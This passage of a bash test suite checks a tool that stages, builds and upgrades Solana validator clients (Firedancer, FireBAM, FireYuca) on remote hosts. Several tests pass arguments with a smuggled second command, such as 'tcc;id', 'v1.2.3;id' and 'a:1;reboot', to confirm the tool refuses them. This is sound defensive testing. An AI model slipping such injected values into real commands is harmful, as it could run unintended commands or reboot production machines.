  out="$(STUB_RESPONSES=$WORK/fd-jitobam.responses reawaken "${bam_args[@]}" --dry-run)"
  assert_contains "$out" 'url = "http://ams.mainnet.bam.jito.wtf:50055"'
  assert_contains "$out" "the node in /home/sol/validator.sh, on FireBAM's port"
  it "on testnet the node is Jito's testnet address"
  fd_host "$WORK/fd-bam-testnet.responses" '' "${KV}${JITO}    --tip-payment-program-pubkey GJHtFqM9agxPmkeKjHny6qiRKrXZALvvFGiKf11QE7hy ${L}    --tip-distribution-program-pubkey DzvGET57TAgEDxvm3ERUM4GNcsAJdqjDLCne9sdfY4wf ${L}"
  sed -i.bak 's/5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d/4uhcVJyU9pJkvQyS88uRDiswHXSCkY3zQawwpjk2NsNY/' "$WORK/fd-bam-testnet.responses"
  out="$(STUB_RESPONSES=$WORK/fd-bam-testnet.responses reawaken "${bam_args[@]}" --dry-run)"
  assert_contains "$out" 'url = "http://testnet.bam.jito.wtf:50055"'
  assert_contains "$out" 'tip_payment_program_addr = "GJHtFqM9agxPmkeKjHny6qiRKrXZALvvFGiKf11QE7hy"'
  it "FireBAM takes no Hexis release, no Yuca client, and is not set up without the Block Engine"
  assert_contains "$(reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --bam --fd-tag 'v26.11.1+concorde.2' || true)" "FireBAM has no prebuilt releases"
  assert_contains "$(reawaken "${bam_args[@]}" --yuca || true)" "Pass one of --bam, --yuca and --concorde"
  assert_contains "$(reawaken "${bam_args[@]}" --concorde || true)" "Pass one of --bam, --yuca and --concorde"
  assert_contains "$(reawaken "${bam_args[@]}" --no-block-engine || true)" "--bam does not go with --no-block-engine"
  assert_contains "$(reawaken "${bam_args[@]}" --hexis-signer "$WORK/signer.json" || true)" "belong to the Hexis Concorde"
  it "a host whose config has the BAM table is recognised as FireBAM without the flag, and keeps its node"
  fd_host "$WORK/fd-bam-live.responses" 'agave_active=inactive\nagave_enabled=disabled\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v26.11.3\nfd_config=yes\nfd_arb=no\nfd_bam=yes' "${KV}${JITO}"
  { printf '%s\n' '*cat /home/sol/firedancer/config.toml*|[tiles.bundle]\n    enabled = true\n    url = "https://ny.mainnet.block-engine.jito.wtf"\n    commission_bps = 1000\n[tiles.bam]\n    enabled = true\n    url = "http://lon.mainnet.bam.jito.wtf:50055"'
    cat "$WORK/fd-bam-live.responses"; } > "$WORK/fd-bam-live.tmp" && mv "$WORK/fd-bam-live.tmp" "$WORK/fd-bam-live.responses"
  out="$(STUB_RESPONSES=$WORK/fd-bam-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-binary "$WORK/binary" --dry-run)"
  assert_contains "$out" "has a [tiles.bam] table: this host has FireBAM"
  assert_not_contains "$out" "this host has vanilla Firedancer"
  assert_not_contains "$out" "this moves the host"
  assert_contains "$out" "BAM node:       http://lon.mainnet.bam.jito.wtf:50055  (carried over from /home/sol/firedancer/config.toml)"
  it "--vanilla there is the move to vanilla Firedancer, without the BAM table"
  out="$(STUB_RESPONSES=$WORK/fd-bam-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --vanilla --fd-binary "$WORK/binary" --dry-run)"
  assert_contains "$out" "is FireBAM (Firedancer with Jito BAM)'s: this moves the host to vanilla Firedancer"
  assert_not_contains "$out" "[tiles.bam]"
  it "--bam on a vanilla host is the move to FireBAM, and needs the binary"
  out="$(STUB_RESPONSES=$WORK/fd-up-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --bam --fd-binary "$WORK/binary" --dry-run)"
  assert_contains "$out" "this moves the host to FireBAM"
  assert_contains "$(grep -A2 -F '[tiles.bam]' <<<"$out")" 'url = "http://mainnet.bam.jito.wtf:50055"'
  assert_contains "$(STUB_RESPONSES=$WORK/fd-up-live.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --bam --dry-run || true)" "--fd-build <tag> builds jito-foundation/firebam on this host; or build it yourself and pass --fd-binary <path>"

  # --- built on the host: --fd-build ---
  bb=(stage --host 1.2.3.4 --ssh-key "$WORK/key" --bam --fd-build v26.12.0)
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${bb[@]}" --dry-run)"
  it "--fd-build names the tag in the plan and shows the build it would run on the host"
  assert_contains "$out" "Build: FireBAM v26.12.0, to be built on this host from github.com/jito-foundation/firebam"
  assert_contains "$out" "[DRY RUN] would build jito-foundation/firebam v26.12.0 on sol@1.2.3.4 as sol, in /home/sol/firedancer/src/firebam:"
  it "the build clones Jito's repository, checks out the tag as a tag, and builds at low priority on half the cores"
  assert_contains "$out" 'git clone --recurse-submodules "https://github.com/jito-foundation/firebam.git" "/home/sol/firedancer/src/firebam"'
  assert_contains "$out" 'git rev-parse --verify --quiet "refs/tags/v26.12.0^{commit}"'
  assert_contains "$out" 'git submodule update --init --recursive --force'
  assert_contains "$out" 'jobs=$(( $(nproc) / 2 ))'
  assert_contains "$out" 'nice -n 10 make -j "$jobs" CC=gcc firedancer'
  it "the binary is taken from where the makefile publishes it, and a build that leaves none is an error"
  assert_contains "$out" 'bin=build/firedancer'
  assert_contains "$out" 'install -m 755 "$bin" "/home/sol/firedancer/firedancer.incoming"'
  assert_contains "$out" "the build finished but left no firedancer binary"
  it "it runs with no sudo and refuses a source directory that is some other repository"
  assert_not_contains "$(sed -n '/would build/,/^built:/p' <<<"$out")" "sudo"
  assert_contains "$out" "is not a clone of https://github.com/jito-foundation/firebam.git"
  it "what was built is written down beside the binary: repository, tag and commit"
  assert_contains "$out" "repository=https://github.com/%s"
  assert_contains "$out" '/home/sol/firedancer/firedancer.incoming.source'
  it "--fd-build-jobs sets the cores it may use"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${bb[@]}" --fd-build-jobs 6 --dry-run)" 'jobs="6"'
  assert_contains "$(reawaken "${bb[@]}" --fd-build-jobs lots || true)" "--fd-build-jobs must be a number of cores"
  it "on a host whose GCC Firedancer refuses, the build uses clang and takes the binary from clang's directory"
  { printf '%s\n' '*gcc -dumpfullversion*|15.2.0'; cat "$WORK/fd-jito.responses"; } > "$WORK/bb-gcc15.responses"
  out="$(STUB_RESPONSES=$WORK/bb-gcc15.responses reawaken "${bb[@]}" --dry-run)"
  assert_contains "$out" "This host's GCC is 15.2.0, which Firedancer refuses to build with"
  assert_contains "$out" 'nice -n 10 make -j "$jobs" CC=clang firedancer'
  assert_contains "$out" "find build/native/clang -path '*/bin/firedancer'"
  assert_contains "$(STUB_RESPONSES=$WORK/bb-gcc15.responses reawaken "${bb[@]}" --fd-build-cc gcc --dry-run)" "CC=gcc firedancer"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${bb[@]}" --fd-build-cc clang --dry-run)" "CC=clang firedancer"
  assert_contains "$(reawaken "${bb[@]}" --fd-build-cc 'tcc;id' || true)" "--fd-build-cc is gcc or clang"
  it "--vanilla builds firedancer-io/firedancer the same way"
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --vanilla --fd-build v26.11.4 --dry-run)"
  assert_contains "$out" 'git clone --recurse-submodules "https://github.com/firedancer-io/firedancer.git" "/home/sol/firedancer/src/firedancer"'
  it "--fd-build takes a source tag only, and one way to get the binary"
  assert_contains "$(reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --bam --fd-build 'v26.11.4+concorde.1' || true)" "--fd-build takes a tag of the source repository"
  assert_contains "$(reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --bam --fd-build 'v1.2.3;id' || true)" "--fd-build takes a tag of the source repository"
  assert_contains "$(reawaken "${bb[@]}" --fd-binary "$WORK/binary" || true)" "Pass one of --fd-build, --fd-binary, --fd-tag and --previous"
  assert_contains "$(reawaken "${bb[@]}" --yuca || true)" "Pass one of --bam, --yuca and --concorde"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --fd-build v26.12.0 --concorde-tables "$T" --hexis-signer "$WORK/signer.json" --dry-run || true)" "say which with --bam or --vanilla"
  it "on a FireBAM host upgrade --fd-build needs no flag to know what to build"
  out="$(STUB_RESPONSES=$WORK/fd-bam-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-build v26.12.0 --dry-run)"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Firedancer v26.11.3 -> v26.12.0, built on the host;"
  assert_contains "$out" "would build jito-foundation/firebam v26.12.0"

  it "a real build asks first when a validator is running, and a no changes nothing"
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses STUB_SCRIPT_LOG="$WORK/bb-no.scripts" SUDO_PASS=pw reawaken "${bb[@]}" <<<"no"; echo "rc=$?")"
  assert_contains "$out" "Jito (sol.service) is running on sol@1.2.3.4"
  assert_contains "$out" "Nothing changed"
  assert_not_contains "$(cat "$WORK/bb-no.scripts" 2>/dev/null)" "make -j"
  it "with a yes it installs the compiler package as root only when it is missing, builds as sol, and stages the result under the tag"
  { printf '%s\n' '*firedancer.incoming version*|26.12.0 (abc123)'; cat "$WORK/fd-jito.responses"; } > "$WORK/bb.responses"
  out="$(STUB_RESPONSES=$WORK/bb.responses STUB_LOG="$WORK/bb.ssh" STUB_SCRIPT_LOG="$WORK/bb.scripts" SUDO_PASS=pw reawaken "${bb[@]}" --yes; echo "rc=$?")"
  scripts="$(cat "$WORK/bb.scripts")"
  assert_contains "$out" "Installing the packages the build needs (build-essential, git)"
  assert_contains "$scripts" "apt-get install -y build-essential git"
  build_as="$(awk '/^### / { who = $0 } /nice -n 10 make/ { print who; exit }' "$WORK/bb.scripts")"
  assert_contains "$build_as" "sol@1.2.3.4 bash -s"
  assert_not_contains "$build_as" "sudo"
  assert_not_contains "$build_as" "monarch@"
  assert_contains "$out" "Staging v26.12.0+firebam (26.12.0 (abc123))"
  assert_contains "$scripts" 'mv firedancer.incoming "releases/v26.12.0+firebam/firedancer"'
  assert_contains "$scripts" 'mv firedancer.incoming.source "releases/v26.12.0+firebam/SOURCE"'
  assert_not_contains "$(cat "$WORK/bb.ssh")" "cat > '/home/sol/firedancer/firedancer.incoming.arise-tmp'"
  it "when the packages are there, root is not used for the build at all"
  { printf '%s\n' '*dpkg -s build-essential git*|yes'; cat "$WORK/bb.responses"; } > "$WORK/bb-pk.responses"
  out="$(STUB_RESPONSES=$WORK/bb-pk.responses STUB_SCRIPT_LOG="$WORK/bb-pk.scripts" SUDO_PASS=pw reawaken "${bb[@]}" --yes; echo "rc=$?")"
  assert_not_contains "$(cat "$WORK/bb-pk.scripts")" "apt-get install"
  assert_contains "$(cat "$WORK/bb-pk.scripts")" 'nice -n 10 make -j "$jobs" CC=gcc firedancer'

  it "a real vanilla stage installs no signer and opens only Firedancer's own ports"
  { printf '%s\n' '*firedancer.incoming version*|v26.11.1 (0123abc)'
    printf '%s\n' '*firedancer mem*|  Total Memory Locked      189 GiB + 644 MiB\n  Required Gigantic Pages  183'
    cat "$WORK/fd-jito.responses"; } > "$WORK/fd-up-stage.responses"
  out="$(STUB_RESPONSES=$WORK/fd-up-stage.responses STUB_SCRIPT_LOG="$WORK/up-stage.scripts" SUDO_PASS=pw reawaken "${up_args[@]}" --yes; echo "rc=$?")"
  scripts="$(cat "$WORK/up-stage.scripts")"
  assert_contains "$out" "rc=0"
  assert_contains "$out" "Staging v26.11.1"
  assert_contains "$out" "stage complete"
  assert_contains "$scripts" 'mkdir -p "releases/v26.11.1"'
  assert_contains "$scripts" "ufw allow 8001/udp"
  assert_not_contains "$scripts" "port ${FD_CONTROL_PORT}"
  assert_not_contains "$scripts" "port ${FD_METRICS_PORT}"
  assert_not_contains "$scripts" "arb-signer.json"
  assert_not_contains "$scripts" "[arb]"
  assert_contains "$scripts" "Description=vanilla Firedancer"

  it "a binary that does not report a plain version is staged under a name made from its checksum"
  sed 's/^\*firedancer.incoming version\*|.*/*firedancer.incoming version*|weird;name here/' "$WORK/fd-up-stage.responses" > "$WORK/fd-up-odd.responses"
  out="$(STUB_RESPONSES=$WORK/fd-up-odd.responses STUB_SCRIPT_LOG="$WORK/up-odd.scripts" SUDO_PASS=pw reawaken "${up_args[@]}" --yes)"
  assert_contains "$out" "Staging build-$(shasum -a 256 "$WORK/binary" | cut -c1-12)"
  assert_not_contains "$(cat "$WORK/up-odd.scripts")" "weird;name"

  # --- FireYuca: Firedancer with the Yuca client, from a public release ---------
  yu_args=(stage --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.3+fireyuca.1' --yuca-builders 'b1.yuca.test:18200,b2.yuca.test:18200')
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${yu_args[@]}" --dry-run)"

  it "a host with no Agave client is a new install: the plan names the config, not Jito or validator.sh"
  sed 's/^\(\*host-facts\*|\)/\1agave_client=no\\nagave_active=inactive\\n/' "$WORK/fd-jito.responses" > "$WORK/fd-only.responses"
  only="$(STUB_RESPONSES=$WORK/fd-only.responses reawaken "${yu_args[@]}" --dry-run)"
  assert_contains "$only" "Plan for sol@1.2.3.4 (new install of FireYuca; this becomes /home/sol/firedancer/config.toml):"
  assert_not_contains "$only" "Jito -> FireYuca"
  assert_not_contains "$only" "known validators in /home/sol/validator.sh"
  assert_contains "$only" "known validators"

  it "a FireYuca tag stages FireYuca, with nothing fetched from Hexis"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Jito -> FireYuca)"
  assert_contains "$out" "Build: firedancer-linux-amd64-zen4"
  assert_not_contains "$out" "Fetching the Concorde config tables"

  it "its config has the client's table and the builders, primary first"
  assert_contains "$out" "# Generated by reawaken.sh — FireYuca (Firedancer with the Yuca client)."
  assert_contains "$out" "[tiles.yucacl]"
  assert_contains "$out" 'builders = [ "b1.yuca.test:18200", "b2.yuca.test:18200" ]'
  assert_contains "$(grep -A1 -F '[tiles.yucacl]' <<<"$out")" "enabled = true"

  it "bundle_streams is left to the build unless given"
  assert_not_contains "$out" "bundle_streams"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${yu_args[@]}" --yuca-bundle-streams 4 --dry-run)" "    bundle_streams = 4"

  it "it has no arb table, no signer, and no Alpenglow key the release only warns about"
  assert_not_contains "$out" "[arb]"
  assert_not_contains "$out" "signer_key_path"
  assert_not_contains "$out" "alpenglow"

  it "it carries the Jito settings over, and keeps metrics on loopback"
  assert_contains "$out" 'url = "https://ny.mainnet.block-engine.jito.wtf"'
  assert_contains "$out" 'prometheus_listen_address = "127.0.0.1"'
  assert_not_contains "$out" "188.40.61.182"

  it "the plan names the builders and the unit says which Firedancer it is"
  assert_contains "$out" "Yuca builders:  b1.yuca.test:18200, then b2.yuca.test:18200  (given; outbound TCP only)"
  assert_contains "$out" "Description=FireYuca (Firedancer with the Yuca client)"

  it "without a Block Engine the plan says what the builder then builds from"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken "${yu_args[@]}" --no-block-engine --dry-run)" "the builder builds from its own TPU only"

  it "FireYuca without builders is refused, and says what the Yuca team needs"
  out="$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.3+fireyuca.1' --dry-run)"
  assert_contains "$out" "FireYuca needs its builders"
  assert_contains "$out" "public IPv4          9.9.9.9"

  it "the builders are also read from the environment"
  assert_contains "$(YUCA_BUILDERS=env.yuca.test:18200 STUB_RESPONSES=$WORK/fd-jito.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.3+fireyuca.1' --dry-run)" 'builders = [ "env.yuca.test:18200" ]'

  it "builders that are not one or two different host:port are refused"
  yu_bad() { reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.3+fireyuca.1' --yuca-builders "$1" --dry-run; }
  assert_contains "$(yu_bad 'https://b1.yuca.test:18200')" "is not host:port"
  assert_contains "$(yu_bad 'b1.yuca.test')" "is not host:port"
  assert_contains "$(yu_bad 'a:1,a:1')" "names the same builder twice"
  assert_contains "$(yu_bad 'a:1,b:1,c:1')" "takes one or two builders"
  assert_contains "$(yu_bad 'a:1;reboot')" "is not host:port"
  assert_contains "$(reawaken "${yu_args[@]}" --yuca-bundle-streams 5 --dry-run)" "--yuca-bundle-streams must be 1 to 4"

  it "a FireYuca tag does not go with --vanilla, --concorde or an arb signer"
  assert_contains "$(reawaken "${yu_args[@]}" --concorde)" "does not go with --vanilla or --concorde"
  assert_contains "$(reawaken "${yu_args[@]}" --hexis-signer "$WORK/signer.json")" "belong to the Hexis Concorde, not to FireYuca"
  assert_contains "$(reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --yuca --fd-tag 'v26.11.1+concorde.4')" "that is not a FireYuca release"

  it "--yuca with no release named takes the newest one"
  out="$(STUB_YUCA_LATEST='v26.11.3+fireyuca.2' STUB_RESPONSES=$WORK/fd-jito.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --yuca --yuca-builders a.test:18200 --dry-run)"
  assert_contains "$out" "Newest FireYuca release: v26.11.3+fireyuca.2"
  it "and stops when the newest cannot be read, or is not a FireYuca tag"
  assert_contains "$(STUB_RESPONSES=$WORK/fd-jito.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --yuca --yuca-builders a.test:18200 --dry-run)" "Could not read the newest release of yuca-gg/fireyuca"
  assert_contains "$(STUB_YUCA_LATEST='v9.9.9' STUB_RESPONSES=$WORK/fd-jito.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --yuca --yuca-builders a.test:18200 --dry-run)" "has an unexpected tag: v9.9.9"

  it "a real FireYuca stage downloads the public release, checks it, and opens only Firedancer's own ports"
  { printf '%s\n' '*firedancer.incoming version*|26.11.3 (2b30dca)'
    printf '%s\n' '*firedancer mem*|  Total Memory Locked      189 GiB + 708 MiB\n  Required Gigantic Pages  183'
    printf '%s\n' '*key-info*|/home/sol/identity.json|/home/sol/unstaked_identity.json|STANDBYpubkey1111111111111111111111111111\n/home/sol/staked_identity.json|/home/sol/staked_identity.json|STAKEDpubkey11111111111111111111111111111\n/home/sol/unstaked_identity.json|/home/sol/unstaked_identity.json|STANDBYpubkey1111111111111111111111111111'
    cat "$WORK/fd-jito.responses"; } > "$WORK/fd-yu-stage.responses"
  out="$(STUB_LOG="$WORK/yu-stage.log" STUB_RESPONSES=$WORK/fd-yu-stage.responses STUB_SCRIPT_LOG="$WORK/yu-stage.scripts" SUDO_PASS=pw reawaken "${yu_args[@]}" --yes; echo "rc=$?")"
  scripts="$(cat "$WORK/yu-stage.scripts")"
  assert_contains "$out" "rc=0"
  assert_contains "$out" "Checksum OK: firedancer-linux-amd64-zen4"
  assert_contains "$out" "Staging v26.11.3+fireyuca.1"
  assert_contains "$out" "stage complete — Jito (sol.service) is still what runs on sol@1.2.3.4"
  assert_contains "$out" "  ./system.sh fireyuca --host 1.2.3.4 --ssh-key $WORK/key"
  assert_contains "$out" "and to go back to Jito afterwards:"
  assert_contains "$out" "  ./system.sh jito --host 1.2.3.4 --ssh-key $WORK/key"
  assert_not_contains "$out" "reawaken.sh cutover"
  assert_contains "$(cat "$WORK/yu-stage.log")" "https://github.com/yuca-gg/fireyuca/releases/download/v26.11.3%2Bfireyuca.1/firedancer-linux-amd64-zen4"

  it "staged on a host with no Agave client, it does not speak of what still runs or of going back to Agave"
  sed 's/^\(\*host-facts\*|\)/\1agave_client=no\\nagave_active=inactive\\n/' "$WORK/fd-yu-stage.responses" > "$WORK/fd-yu-only.responses"
  only="$(STUB_LOG="$WORK/yu-only.log" STUB_RESPONSES=$WORK/fd-yu-only.responses STUB_SCRIPT_LOG="$WORK/yu-only.scripts" SUDO_PASS=pw reawaken "${yu_args[@]}" --yes; echo "rc=$?")"
  assert_contains "$only" "rc=0"
  assert_contains "$only" "stage complete — no validator is running on sol@1.2.3.4 yet"
  assert_not_contains "$only" "is still what runs"
  assert_not_contains "$only" "go back to Agave"
  assert_not_contains "$only" "rollback --host"

  it "the FireYuca release is fetched from its public page"
  assert_contains "$(cat "$WORK/yu-stage.log")" "https://github.com/yuca-gg/fireyuca/releases/download/v26.11.3%2Bfireyuca.1/fireyuca_26.11.3%2Bfireyuca.1_checksums.txt"
  assert_not_contains "$(cat "$WORK/yu-stage.log")" "gh "
  assert_contains "$scripts" 'mkdir -p "releases/v26.11.3+fireyuca.1"'
  assert_contains "$scripts" "[tiles.yucacl]"
  assert_contains "$scripts" "ufw allow 8001/udp"
  assert_not_contains "$scripts" "port ${FD_CONTROL_PORT}"
  assert_not_contains "$scripts" "arb-signer.json"
  it "and ends by saying what the Yuca team has to list"
  assert_contains "$out" "validator identity   STAKEDpubkey11111111111111111111111111111"
  assert_contains "$out" "standby identity     STANDBYpubkey1111111111111111111111111111"
  assert_contains "$out" "public IPv4          9.9.9.9"

  it "a release whose checksum does not match, or that has none, is not used"
  out="$(STUB_YUCA_BAD_SUM=1 STUB_RESPONSES=$WORK/fd-yu-stage.responses STUB_SCRIPT_LOG="$WORK/yu-bad.scripts" SUDO_PASS=pw reawaken "${yu_args[@]}" --yes; echo "rc=$?")"
  assert_contains "$out" "Checksum mismatch for firedancer-linux-amd64-zen4"
  assert_contains "$out" "rc=1"
  assert_not_contains "$(cat "$WORK/yu-bad.scripts" 2>/dev/null)" "firedancer.incoming"
  out="$(STUB_YUCA_NO_CHECKSUMS=1 STUB_RESPONSES=$WORK/fd-yu-stage.responses SUDO_PASS=pw reawaken "${yu_args[@]}" --yes; echo "rc=$?")"
  assert_contains "$out" "cannot be verified, so it is not used"
  assert_contains "$out" "rc=1"

  it "a host whose config has the Yuca table is recognised as FireYuca, and its builders are carried over"
  YU_LIVE='agave_active=inactive\nagave_enabled=disabled\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v26.11.3+fireyuca.1\nfd_config=yes\nfd_arb=no\nfd_yuca=yes'
  { printf '%s\n' '*cat /home/sol/firedancer/config.toml*|[tiles.bundle]\n    enabled = true\n    url = "https://ny.mainnet.block-engine.jito.wtf"\n    commission_bps = 1000\n[tiles.yucacl]\n    enabled = true\n    builders = [ "kept1.test:18200", "kept2.test:18200" ]\n    bundle_streams = 2'
    fd_host "$WORK/fd-yu-live.host" "$YU_LIVE" "${KV}${JITO}"; cat "$WORK/fd-yu-live.host"; } > "$WORK/fd-yu-live.responses"
  out="$(STUB_RESPONSES=$WORK/fd-yu-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.3+fireyuca.2' --dry-run)"
  assert_contains "$out" 'builders = [ "kept1.test:18200", "kept2.test:18200" ]'
  assert_contains "$out" "    bundle_streams = 2"
  assert_contains "$out" "(carried over from /home/sol/firedancer/config.toml; outbound TCP only)"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Firedancer v26.11.3+fireyuca.1 -> v26.11.3+fireyuca.2;"
  out="$(STUB_RESPONSES=$WORK/fd-yu-live.responses reawaken status --host 1.2.3.4 --ssh-key "$WORK/key")"
  assert_contains "$out" "has the Yuca client's table: this host has FireYuca"
  assert_contains "$out" "(FireYuca)"

  it "upgrade --yuca there takes the newest release"
  out="$(STUB_YUCA_LATEST='v26.11.4+fireyuca.1' STUB_RESPONSES=$WORK/fd-yu-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --yuca --dry-run)"
  assert_contains "$out" "(Firedancer v26.11.3+fireyuca.1 -> v26.11.4+fireyuca.1;"

  it "a FireYuca tag on a Concorde host is the move to FireYuca: Hexis loses its way in, the signer stays"
  fd_host "$WORK/fd-cc-yu.responses" 'agave_active=inactive\nagave_enabled=disabled\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v26.11.1+concorde.4\nfd_config=yes\nfd_arb=yes\nfd_yuca=no\nfd_signer=yes' "${KV}${JITO}"
  out="$(STUB_RESPONSES=$WORK/fd-cc-yu.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.3+fireyuca.1' --yuca-builders a.test:18200,b.test:18200 --dry-run)"
  assert_contains "$out" "this moves the host to FireYuca (Firedancer with the Yuca client)"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Firedancer with the Hexis Concorde v26.11.1+concorde.4 -> FireYuca (Firedancer with the Yuca client) v26.11.3+fireyuca.1;"
  assert_contains "$out" "Firewall:       the rules letting Hexis reach Control ${FD_CONTROL_PORT} and metrics ${FD_METRICS_PORT} are removed"
  assert_contains "$out" "Arb signer:     /home/sol/firedancer/arb-signer.json is left where it is, unused"
  assert_contains "$out" "[tiles.yucacl]"
  assert_not_contains "$out" "[arb]"

  it "a Hexis release on a FireYuca host is the move to the Concorde"
  out="$(STUB_RESPONSES=$WORK/fd-yu-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.1+concorde.4' --concorde-tables "$T" --hexis-signer "$WORK/signer.json" --dry-run)"
  assert_contains "$out" "is FireYuca (Firedancer with the Yuca client)'s: this moves the host to Firedancer with the Hexis Concorde"
  assert_not_contains "$out" "[tiles.yucacl]"

  it "--vanilla on a FireYuca host is the move to vanilla Firedancer, without the client's table"
  out="$(STUB_RESPONSES=$WORK/fd-yu-live.responses reawaken upgrade --host 1.2.3.4 --ssh-key "$WORK/key" --vanilla --fd-binary "$WORK/binary" --dry-run)"
  assert_contains "$out" "this moves the host to vanilla Firedancer"
  assert_not_contains "$out" "[tiles.yucacl]"
  assert_contains "$out" "alpenglow = true"

  it "an AgaveYuca host hands its builders to FireYuca"
  fd_host "$WORK/fd-ay.responses" "" "${KV}${JITO}    --yuca-builders ay1.test:18200,ay2.test:18200 ${L}    --yuca-bundle-streams 3 ${L}"
  out="$(STUB_RESPONSES=$WORK/fd-ay.responses reawaken stage --host 1.2.3.4 --ssh-key "$WORK/key" --fd-tag 'v26.11.3+fireyuca.1' --dry-run)"
  assert_contains "$out" "Plan for sol@1.2.3.4 (AgaveYuca -> FireYuca)"
  assert_contains "$out" 'builders = [ "ay1.test:18200", "ay2.test:18200" ]'
  assert_contains "$out" "    bundle_streams = 3"

  # --- between the two Firedancers, on a host that runs one --------------------
  sw=(upgrade --host 1.2.3.4 --ssh-key "$WORK/key")
  CC_LIVE='agave_active=inactive\nagave_enabled=disabled\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v26.10.8+concorde.4\nfd_config=yes\nfd_arb=yes\nfd_signer=yes'
  OS_LIVE='agave_active=inactive\nagave_enabled=disabled\nfd_active=active\nfd_enabled=enabled\nfd_unit=yes\nfd_release=v26.11.0\nfd_config=yes\nfd_arb=no'
  # sw_host <file> <facts> <validator.sh lines> — a host the move can really be run on
  # fd_host writes a file of its own, which is then read in. Handing it
  # /dev/stdout would open the response file a second time, and on Linux that
  # truncates the lines already written to it.
  sw_host() {
    { printf '%s\n' '*firedancer.incoming version*|v26.11.1 (0123abc)'
      printf '%s\n' '*firedancer mem*|  Total Memory Locked      189 GiB + 644 MiB\n  Required Gigantic Pages  183'
      printf '%s\n' '*diff -u*|-[arb]'
      fd_host "$1.host" "$2" "$3"; cat "$1.host"; } > "$1"
  }
  sw_host "$WORK/sw-cc.responses" "$CC_LIVE" "${KV}${JITO}"
  sw_host "$WORK/sw-cc-hexis.responses" "$CC_LIVE" "${KV}${JITO}${HEXIS}"
  sw_host "$WORK/sw-os.responses" "$OS_LIVE\nfd_signer=yes" "${KV}${JITO}"

  out="$(STUB_RESPONSES=$WORK/sw-cc.responses reawaken "${sw[@]}" --vanilla --fd-binary "$WORK/binary" --dry-run)"
  it "upgrade --vanilla on a Concorde host is the move to vanilla Firedancer, and says so"
  assert_contains "$out" "this moves the host to vanilla Firedancer"
  assert_contains "$out" "Plan for sol@1.2.3.4 (Firedancer with the Hexis Concorde v26.10.8+concorde.4 -> vanilla Firedancer binary;"
  it "its config is the vanilla one"
  assert_contains "$out" "# Generated by reawaken.sh — vanilla Firedancer."
  assert_not_contains "$out" "[arb]"
  it "the plan says what Hexis loses its way in to, and that the signer stays"
  assert_contains "$out" "Firewall:       the rules letting Hexis reach Control ${FD_CONTROL_PORT} and metrics ${FD_METRICS_PORT} are removed"
  assert_contains "$out" "Arb signer:     /home/sol/firedancer/arb-signer.json is left where it is, unused"
  it "and perch is pointed at where the metrics went"
  assert_contains "$out" "[DRY RUN] point perch at where Firedancer's metrics are now"

  printf '%b' '*PF_MIRROR=*|snapshot pre-download: https://snapshots.avorio.network/mainnet-beta did not answer — skipped\n' > "$WORK/sw-mirror-down.script-responses"
  out="$(printf 'yes\nyes\nno\n' | STUB_RESPONSES=$WORK/sw-cc.responses STUB_SCRIPT_RESPONSES="$WORK/sw-mirror-down.script-responses" \
        STUB_SCRIPT_LOG="$WORK/sw-ask.scripts" SUDO_PASS=pw reawaken "${sw[@]}" --vanilla --fd-binary "$WORK/binary" --now; echo "rc=$?")"
  it "an upgrade whose pre-download failed says why and asks again before the restart"
  assert_contains "$out" "The full snapshot was not pre-downloaded: https://snapshots.avorio.network/mainnet-beta did not answer — skipped"
  it "and does not restart Firedancer when the answer is no"
  assert_contains "$out" "Not restarted."
  assert_contains "$out" "rc=0"
  assert_not_contains "$(cat "$WORK/sw-ask.scripts")" "systemctl start firedancer"

  out="$(STUB_RESPONSES=$WORK/sw-cc.responses STUB_SCRIPT_LOG="$WORK/sw-cc.scripts" SUDO_PASS=pw reawaken "${sw[@]}" --vanilla --fd-binary "$WORK/binary" --yes --now; echo "rc=$?")"
  scripts="$(cat "$WORK/sw-cc.scripts")"
